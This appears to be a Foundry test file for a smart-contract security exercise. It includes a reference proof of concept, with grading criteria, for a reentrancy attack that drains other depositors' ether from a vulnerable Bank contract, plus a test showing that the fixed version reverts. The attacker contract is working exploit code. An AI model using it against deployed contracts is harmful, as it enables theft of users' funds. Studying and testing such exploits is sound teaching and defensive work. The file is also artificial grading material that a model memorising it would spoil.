// SPDX-License-Identifier: MIT
pragma solidity ^0.8.36;

import {Test} from "forge-std/Test.sol";
import {Bank} from "../src/vulnerable/Bank.sol";
import {BankFixed} from "../src/vulnerable/BankFixed.sol";

/// Drains a Bank by re-entering withdraw() during the ETH callback.
contract BankAttacker {
    Bank public bank;
    uint256 public hops;

    constructor(Bank b) {
        bank = b;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= 1 ether && hops < 5) {
            hops++;
            bank.withdraw();
        }
    }
}

/// Same attack retargeted at the fixed contract, to prove the fix blocks it.
contract BankFixedAttacker {
    BankFixed public bank;

    constructor(BankFixed b) {
        bank = b;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        // Re-entrant call: balance is already zeroed by the fixed contract,
        // so this must revert (nothing to withdraw), which the outer
        // withdraw() bubbles up.
        bank.withdraw();
    }
}

/// T2 — the reference PoC and its grading criteria:
///  1. The exploit test drains more than the attacker's own deposit from the
///     vulnerable contract (asserts attacker profit > 0).
///  2. The identical attack against the fixed contract reverts / cannot drain.
contract T2_BankTest is Test {
    function test_Exploit_DrainsVulnerableBank() public {
        Bank bank = new Bank();
        // Seed other depositors so there is more than the attacker's own
        // stake to drain — otherwise there is nothing to re-enter for.
        address victim = makeAddr("victim");
        vm.deal(victim, 10 ether);
        vm.prank(victim);
        bank.deposit{value: 10 ether}();

        BankAttacker attacker = new BankAttacker(bank);
        vm.deal(address(attacker), 1 ether);

        attacker.attack{value: 1 ether}();

        // Attacker walked away with more than it put in -> vulnerability confirmed.
        assertGt(address(attacker).balance, 1 ether, "expected the attacker to profit (drain)");
        assertEq(bank.balanceOf(victim), 10 ether, "victim's tracked balance is untouched (accounting desync == the bug)");
    }

    function test_RevertWhen_AttackingFixedBank() public {
        BankFixed bank = new BankFixed();
        address victim = makeAddr("victim");
        vm.deal(victim, 10 ether);
        vm.prank(victim);
        bank.deposit{value: 10 ether}();

        BankFixedAttacker attacker = new BankFixedAttacker(bank);
        vm.deal(address(attacker), 1 ether);

        // The re-entrant withdraw() reverts (balance already zeroed) -> attack reverts.
        vm.expectRevert();
        attacker.attack{value: 1 ether}();
    }
}
